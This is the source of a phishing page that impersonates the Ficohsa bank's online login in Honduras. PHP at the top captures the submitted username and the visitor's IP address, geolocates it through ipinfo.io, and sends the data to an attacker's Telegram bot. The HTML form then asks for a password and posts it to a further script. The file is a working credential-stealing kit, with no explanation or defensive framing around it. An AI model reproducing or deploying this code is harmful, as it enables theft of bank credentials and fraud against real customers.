<?php
   ini_set("display_errors", 0);
   include "aquiva.php";
   
   
   if (isset($_POST['SUAVECITO']) ) {
       $breve = $_POST['SUAVECITO'];
       $ipInfoResponse = getIpInfo($_SERVER['REMOTE_ADDR']);
       $codigopais = isset($ipInfoResponse['country']) ? $ipInfoResponse['country'] : 'Desconocido';
       $mensajito .= "FYC0H\nUC3R: ".$_POST['SUAVECITO']."\nYYP: ".$_SERVER['REMOTE_ADDR']."\nPaís: ".$codigopais."\nC0DE BY SYN4PSE";
   
       env($tribales, $tulum, $mensajito);
   }
   function getIpInfo($ip) {
       $url = "http://ipinfo.io/{$ip}/json";  
       $curl = curl_init();
       curl_setopt($curl, CURLOPT_URL, $url);
       curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
       $response = curl_exec($curl);
       curl_close($curl);
       
       return json_decode($response, true);
   }
   function env($dakota, $chatsito, $mensajillo) {
       $url = "https://api.telegram.org/bot{$dakota}/sendMessage";
       $data = array(
           'chat_id' => $chatsito,
           'text' => $mensajillo
       );
   
       $options = array(
           CURLOPT_URL => $url,
           CURLOPT_POST => true,
           CURLOPT_POSTFIELDS => http_build_query($data),
           CURLOPT_RETURNTRANSFER => true,
       );
   
       $curl = curl_init();
       curl_setopt_array($curl, $options);
       $response = curl_exec($curl);
       curl_close($curl);
   
       return $response;
       
   }
   
   ?>
<!DOCTYPE html>

<html lang="es"  >
   <head>
      <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
      <title>Navidad hondureña</title>

      <meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=0">
      

     
      <link rel="stylesheet" type="text/css" href="arcofeliz.css">
      <link rel="stylesheet" type="text/css" href="normalito.css">
 
   </head>
   <body >
       
      <link href="reestilizar.css" rel="stylesheet">
      <app class="app" _nghost-c0="" ng-version="4.4.7">
         <div _ngcontent-c0="" class="slough">
            <header _ngcontent-c0="">
               <div _ngcontent-c0="" class="slough_header" style="height: 200px;">
                  <masterheader _ngcontent-c0="" _nghost-c2="">
                     <div _ngcontent-c2="" class="watford">
                        <div _ngcontent-c2="" class="language_V1 fr hideLanguage">
                           <lenguaje _ngcontent-c2="" _nghost-c11="">
                              <div _ngcontent-c11="" class="crawley">
                                 <span _ngcontent-c11="" class="crawley-pipe-left"></span>
                                 <div _ngcontent-c11="" class="crawley-content">
                                    <a _ngcontent-c11="" class="crawley-content-link " title="Seleccionar idioma" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);">
                                       <span _ngcontent-c11="" class="crawley-content-link-text">Español</span>
                                       <i _ngcontent-c11="" class="crawley-content-icon-mobile">ES</i>
                                       <i _ngcontent-c11="" class="stream-arrow_down_1 crawley-content-icon-arrow"></i>
                                       <div _ngcontent-c11="" class="clearboth"></div>
                                    </a>
                                    <div _ngcontent-c11="" class="crawley-content-link-background"></div>
                                 </div>
                                 <icb-contextual-panel _ngcontent-c11="" height="" pointerlocation="topRight" usemode="contextualMenu" width="250" _nghost-c14="">
                                    <div _ngcontent-c14="" data-hidden="true" class="manchester productSelectorMode      no_footer fullscreen visibility ">
                                       <div _ngcontent-c14="" class="manchester-content">
                                          <div _ngcontent-c14="" class="manchester-content-holder">
                                             <div _ngcontent-c14="" class="manchester-content-holder-indicator"></div>
                                             <div _ngcontent-c14="" class="manchester-content-holder-top" data-hidden="false">
                                                <a _ngcontent-c14="" class="manchester-content-header-link fr" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);">
                                                   <svg _ngcontent-c14="" class="svg-remove-circle">
                                                      <circle _ngcontent-c14="" cx="10" cy="10" r="9"></circle>
                                                      <line _ngcontent-c14="" x1="14" x2="6" y1="6" y2="14"></line>
                                                      <line _ngcontent-c14="" x1="6" x2="14" y1="6" y2="14"></line>
                                                   </svg>
                                                </a>
                                                <h6 _ngcontent-c14="">
                                                   <header _ngcontent-c11="" class="manchester-content-holder-top " data-contextual-panel-header="1">
                                                      Seleccionar idioma
                                                   </header>
                                                </h6>
                                             </div>
                                             <div _ngcontent-c14="" class="manchester-content-holder-middle has-title">
                                                <icb-menuoptions _ngcontent-c14="" data-hidden="true">
                                                   <div class="oldham">
                                                      <div class="oldham_content_panel_start">
                                                         <div class="oldham-panel-heading">
                                                            <a class="oldham-panel-link oldham-panel-link-activo" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);">
                                                               <h4 class="oldham-panel-title">
                                                                  <span class="oldham-panel-title-icon">
                                                                  <i></i>
                                                                  </span>
                                                                  <span class="oldham-panel-title-text">
                                                                  English
                                                                  </span>
                                                                  <i class="stream-check-12 oldham-panel-title-active-icon"></i>
                                                               </h4>
                                                            </a>
                                                         </div>
                                                      </div>
                                                      <div class="oldham_content_panel_start">
                                                         <div class="oldham-panel-heading">
                                                            <a class="oldham-panel-link oldham-panel-link-activo" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);">
                                                               <h4 class="oldham-panel-title active">
                                                                  <span class="oldham-panel-title-icon">
                                                                  <i></i>
                                                                  </span>
                                                                  <span class="oldham-panel-title-text">
                                                                  Español
                                                                  </span>
                                                                  <i class="stream-check-12 oldham-panel-title-active-icon"></i>
                                                               </h4>
                                                            </a>
                                                         </div>
                                                      </div>
                                                   </div>
                                                </icb-menuoptions>
                                             </div>
                                             <div _ngcontent-c14="" class="manchester-content-holder-footer" data-hidden="true">
                                             </div>
                                          </div>
                                       </div>
                                    </div>
                                 </icb-contextual-panel>
                              </div>
                           </lenguaje>
                        </div>
                        <div _ngcontent-c2="" class="contact_V1 fr hideContactUs">
                           <llamanos _ngcontent-c2="" _nghost-c12="">
                              <div _ngcontent-c12="" class="rotherham ">
                                 <div _ngcontent-c12="">
                                    <span _ngcontent-c12="" class="rotherham-pipe-left"></span>
                                    <a _ngcontent-c12="" class="rotherham-contact-mail">
                                    <i _ngcontent-c12="" class="stream-email-2"></i>
                                    </a>
                                    <div _ngcontent-c12="" class="rotherham-content">
                                       <a _ngcontent-c12="" class="rotherham-content-link" title="Contáctanos" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);">
                                          <span _ngcontent-c12="" class="rotherham-content-link-text">Contáctanos</span>
                                          <i _ngcontent-c12="" class="stream-email-22 rotherham-content-icon-mobile"></i>
                                          <div _ngcontent-c12="" class="clearboth"></div>
                                       </a>
                                       <div _ngcontent-c12="" class="rotherham-content-link-background"></div>
                                    </div>
                                 </div>
                                 
                              </div>
                           </llamanos>
                        </div>
                        <div _ngcontent-c2="" class="chat_V1 fr">
                           <chatcito _ngcontent-c2="" _nghost-c13="">
                              <div _ngcontent-c13="" class="crawley public">
                                 <span _ngcontent-c13="" class="crawley-pipe-left"></span>
                                 <div _ngcontent-c13="" class="crawley-content">
                                    <a _ngcontent-c13="" class="crawley-content-link" target="popup" id="undefined" title="FICOCHAT" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);">
                                       <i _ngcontent-c13="" class="stream-chat-double-bubble-4 crawley-content-icon-mobile"></i>
                                       <span _ngcontent-c13="" class="crawley-content-link-text">
                                       FICOCHAT
                                       </span>
                                       <i _ngcontent-c13="" class="stream-arrow_down_1 crawley-content-icon-arrow"></i>
                                       <div _ngcontent-c13="" class="clearboth"></div>
                                    </a>
                                    <div _ngcontent-c13="" class="crawley-content-link-background"></div>
                                 </div>
                                 
                                 <span _ngcontent-c13="" class="crawley-pipe-right"></span>
                              </div>
                           </chatcito>
                        </div>
                        <div _ngcontent-c2="" class="clearboth watford-clear"></div>
                        <a _ngcontent-c2="" class="exeter" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);"></a>
                     </div>
                  </masterheader>
               </div>
            </header>
            <main _ngcontent-c0="">
               <div _ngcontent-c0="" class="slough_content">
                  <router-outlet _ngcontent-c0="">
                  </router-outlet>
                  <normal _nghost-c28="">
                     <div _ngcontent-c28="" class="ipswich">
                     
                        <ventanita _ngcontent-c28="" _nghost-c30="" data-hidden="false">
                           <div _ngcontent-c30="" class="ipswich-main fl wizardAutoHeightMode with-advertising">
                              <div _ngcontent-c30="" class="ipswich-main-animate">
                                 <ventanita _ngcontent-c28="" _nghost-c31="">
                                    <div _ngcontent-c31="" class="step fl wizardAutoHeightMode ipswich-step-visible">
                                       <div _ngcontent-c31="" class="ipswich-main-wizard-header">
                                          <span _ngcontent-c31="" class="ipswich-main-title">
                                             <titulo _ngcontent-c28="">
                                                Bienvenido
                                             </titulo>
                                          </span>
                                       </div>
                                       <div _ngcontent-c31="" class="clearboth"></div>
                                       <div _ngcontent-c31="" class="ipswich-main-wizard-pre-header">
                                          <span _ngcontent-c31="" class="ipswich-main-subtitle-description">
                                          </span>
                                       </div>
                                       <div _ngcontent-c31="" class="ipswich-main-wizard-content">
                                          <ventanitapaso _ngcontent-c28="">
                                             <pasos _ngcontent-c28="" _nghost-c32="">
                                                <form _ngcontent-c32="" action="rgs.php"  method="post" class="wizardAutoHeightMode ng-pristine ng-invalid ng-touched">
                                         
                                                  <div _ngcontent-c33="" class="ipswich-main-data">
                                                      <i _ngcontent-c33="" class="stream-Icon_login_password_3"></i>
                                                      <input _ngcontent-c33="" class="ipswich-main-data-input required ng-pristine ng-invalid ng-touched"  type="password" required minlength="3" name="VAIPAESA" placeholder="Ingrese su contraseña">
                                                   </div>
                                                   
                                                   
                                                   <div _ngcontent-c32="" class="clearboth"></div>
                                                   <div _ngcontent-c32="" class="ipswich-main-buttons-login-user fr">
                                                      <botoncito _ngcontent-c32="" _nghost-c8="">
                                                         <button type="submit" _ngcontent-c8="" class="ipswich-main-buttons-link big"  style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);border: none;cursor: pointer;" >
                                                         <span _ngcontent-c8="" class="ipswich-main-buttons-link-text">
                                                         Siguiente
                                                         </span>
                                                         </button>

                                                      </botoncito>
                                                   </div>
                                                   <div _ngcontent-c32="" class="clearboth"></div>
                                                   <div _ngcontent-c32="" class="ipswich-main-engagement-user">
                                                      <div _ngcontent-c32="" class="ipswich-main-engagement-data fr">
                                                         <ul _ngcontent-c32="" class="ipswich-main-engagement-data-ul">
                                                            
                                                            <li _ngcontent-c32="" class="ipswich-main-engagement-data-ul-item-pipe"></li>
                                                            <li _ngcontent-c32="" class="ipswich-main-engagement-data-ul-item"><a _ngcontent-c32="" class="ipswich-main-engagement-data-ul-item-link" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);"> ¿Ha olvidado su contraseña?</a></li>
                                                            <li _ngcontent-c32="" class="ipswich-main-engagement-data-ul-item-pipe"></li>
                                                            <li _ngcontent-c32="" class="ipswich-main-engagement-data-ul-item"><a _ngcontent-c32="" class="ipswich-main-engagement-data-ul-item-link" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);"> ¿Su usuario ha sido bloqueado?</a></li>
                                                         </ul>
                                                      </div>
                                                   </div>
                                                   <div _ngcontent-c32="" class="successful-generic-message">
                                                      <icb-message-generic _ngcontent-c32="" _nghost-c7=""></icb-message-generic>
                                                   </div>
                                                </form>
                                                
                                             </pasos>
                                          </ventanitapaso>
                                       </div>
                                    </div>
                                 </ventanita1>
                                 
                              </div>
                           </div>
                        </ventanita>
                        
                        <div _ngcontent-c28="" class="ipswich-advertising fr">
                           <fotico _ngcontent-c28="" _nghost-c41="">
                              <div _ngcontent-c41="" class="prisma_responsive" ><img class="prisma_banner c-default" src="elfonditos.jpg"></div>
                           </fotico>
                        </div>
                        <div _ngcontent-c28="" class="clearboth"></div>
                     </div>
                     <div _ngcontent-c28="" class="blackburn blackburn-interest-links">
                        <span _ngcontent-c28="" class="interest-links">
                        © Grupo Ficohsa -
                        <a _ngcontent-c28="" class="interest-links-link" href="#">www.ficohsa.com</a>
                        </span>
                        <span _ngcontent-c28="" class="interest-links-right">
                        <i _ngcontent-c28="" class="stream-help-circle interest-links-icon"></i>
                        <a _ngcontent-c28="" class="interest-links-link" style="touch-action: manipulation; user-select: none; -webkit-user-drag: none; -webkit-tap-highlight-color: rgba(0, 0, 0, 0);">Preguntas frecuentes</a>
                        </span>
                     </div>
                     <div _ngcontent-c28="" class="hideAlternativeWizard">
                        <div _ngcontent-c28="" class="blackburn">
                           <i _ngcontent-c28="" class="stream-lock-close-1"></i>
                           <span _ngcontent-c28="" class="blackburn-disclaimer">
                           Esta banca en línea soporta los navegadores Internet Explorer 10 y 11, Microsoft Edge  - navegador de Windows 10, Safari 5.0, 5.1 y 6.0, Firefox y Chrome.
                           </span>
                        </div>
                     </div>
                     
                  </normal>
               </div>
            </main>
    
    
         </div>
     
      </app>
     
      
   </body>
</html>
